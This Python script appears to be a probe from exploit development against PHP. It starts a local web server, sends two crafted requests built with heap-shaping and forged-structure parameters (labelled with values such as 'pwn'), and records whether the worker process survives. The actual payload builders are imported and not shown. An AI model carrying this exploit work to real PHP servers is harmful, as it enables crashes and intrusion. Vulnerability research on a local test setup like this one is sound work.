"""A1 + B1 worker-survival probe under a controlled process environment."""
import argparse, json, os, sys, time
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import a1_dbg, a1_tune, remote_shape, run_b1


def make_aa():
    return argparse.Namespace(
        parts=1375, depth=64, key_pad=90, fillers=14, big=198, big_len=8000,
        big2=0, big2_len=100000, burners=21, burner_len=4000,
        fs10=36, fs10_len=90, fs9=0, fs9_len=79, d9=0, d9_len=65,
        early_d9=0, early_d9_len=65, early_f5=0, early_f5_len=30,
        progress_len=4000, d6=73, d6_len=35, d10=0, d10_len=78, tail=0,
        tail_len=35, tail_long=0, drain=0, drain_len=7,
        file_after_drain=False, tail_long_len=8000, reorder=True,
        path="/test.php?q0000000=v&q0000001=v&q0000002=v&q0000003=v&q0000004=v",
    )


def make_ba():
    return argparse.Namespace(
        fields=0, vlen=16, gcount=0, gpages=511, id_page=0xa5,
        id_off=0xe70, fake_len=0xF0000, mod_page=0, mod_off=0,
        fill_mode="zero", valid_id=False, tight=False, data_start=0x1010,
        no_trunc=False, tight_extra=0x20, forge_every_page=True, fake_rc=0,
        g_split=0, xfields=400, xdepth=12, x_after_g=-1,
        file_pos="none", prepad=0, prepad_len=20, postpad=0, postpad_len=20,
        sid_pos="early", sid="s", progress_pos="first", b1_path="/blank.php",
        b1_query="", b1_port=8080, zval_hex="", gspec="511x14,400,511",
        bigfields=[], post_progress_big=[], forge=0, forge_field=-1,
        prog_val=b"pwn",
    )


def load_env(path, fix_user=False, extra=None):
    data = json.load(open(path, encoding="utf-8"))
    env = dict(data)
    env.pop("Variable", None)
    env.pop("AP_PARENT_PID", None)
    if fix_user:
        home = os.path.expanduser("~")
        for k, v in list(env.items()):
            if isinstance(v, str) and ("C:\\Users\\eq59" in v or "C:/Users/eq59" in v):
                env[k] = v.replace("C:\\Users\\eq59", home).replace("C:/Users/eq59", home.replace("\\", "/"))
            if isinstance(v, str) and "C:\\Users\\xiao3" in v and os.getlogin() != "xiao3":
                pass
    if extra:
        env.update(extra)
    return env


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--env-json", default="")
    ap.add_argument("--fix-user", action="store_true")
    ap.add_argument("--from-os", action="store_true")
    ap.add_argument("--tag", default="envprobe")
    ap.add_argument("--b1", type=int, default=1)
    args = ap.parse_args()

    remote_shape.set_ini({
        "session.use_strict_mode": "0", "memory_limit": "128M",
        "post_max_size": "8M", "upload_max_filesize": "2M",
        "max_input_vars": "1000", "session.name": "PHPSESSID",
        "session.sid_length": "26", "session.upload_progress.enabled": "1",
        "session.sid_bits_per_character": "5", "session.save_path": "",
    })
    env = None
    if args.env_json:
        env = load_env(args.env_json, fix_user=args.fix_user)
    elif args.from_os:
        env = dict(os.environ)
    print("ENV source=%s vars=%s" % (args.env_json or ("os" if args.from_os else "inherit"),
                                     len(env) if env else "-"), flush=True)
    remote_shape.stop_httpd()
    if not remote_shape.start_httpd(env=env):
        print("START_FAIL", flush=True)
        return 2
    print("PID0", remote_shape.child_pid(), flush=True)
    time.sleep(1.0)
    aa = make_aa()
    raw_a = a1_dbg.send(a1_tune.build(aa), aa.path, port=8080, chunked=True)
    print("A1 RESP", len(raw_a), flush=True)
    time.sleep(1.0)
    print("PID_AFTER_A1", remote_shape.child_pid(), flush=True)
    if args.b1:
        ba = make_ba()
        body_b1, _ = run_b1.build_b1(ba)
        try:
            raw_b1 = run_b1.send_b1(ba, body_b1, path="/blank.php", port=8080)
            print("B1 RESP", len(raw_b1), flush=True)
        except Exception as e:
            print("B1 ERR", repr(e), flush=True)
        for i in range(6):
            time.sleep(1.0)
            print("T+%d pid=%d" % (i + 1, remote_shape.child_pid()), flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
